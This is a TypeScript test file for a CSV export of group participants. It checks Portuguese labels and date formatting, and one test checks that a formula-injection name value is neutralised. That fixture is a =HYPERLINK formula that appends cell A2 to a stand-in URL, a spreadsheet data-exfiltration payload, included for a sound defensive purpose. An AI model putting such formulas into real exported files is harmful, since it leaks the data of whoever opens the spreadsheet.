/**
 * CSV de participantes (puro).
 *   cd backend && node --import tsx --test src/modules/launches/launch.csv.test.ts
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { participantsCsv } from "./launch.csv.js";

const row = {
  phone: "+5511999990000",
  name: '=HYPERLINK("http://x/?"&A2,"clique")',
  status: "ACTIVE",
  classification: "WARM",
  engagementScore: 50,
  groupIds: ["grp_1"],
  joinedAt: new Date("2026-11-20T23:30:00.000Z"),
  leftAt: null,
};

test("nome que começa com = vira texto (sem fórmula) e telefone fica intacto", () => {
  const csv = participantsCsv([row], new Map([["grp_1", "VIP 1"]]));
  const line = csv.split("\r\n")[1];
  assert.ok(line.startsWith("+5511999990000;"), line);
  assert.ok(line.includes(`"'=HYPERLINK(""http://x/?""&A2,""clique"")"`), line);
  assert.ok(!/;=/.test(line));
});

test("grupos pelo nome, status em português e data em BRT", () => {
  const csv = participantsCsv([row], new Map([["grp_1", "VIP 1"]]));
  assert.ok(csv.startsWith("﻿Telefone;Nome;Status"));
  const line = csv.split("\r\n")[1];
  assert.ok(line.includes(";Ativo;WARM;50;VIP 1;20/11/2026 20:30;"), line);
});
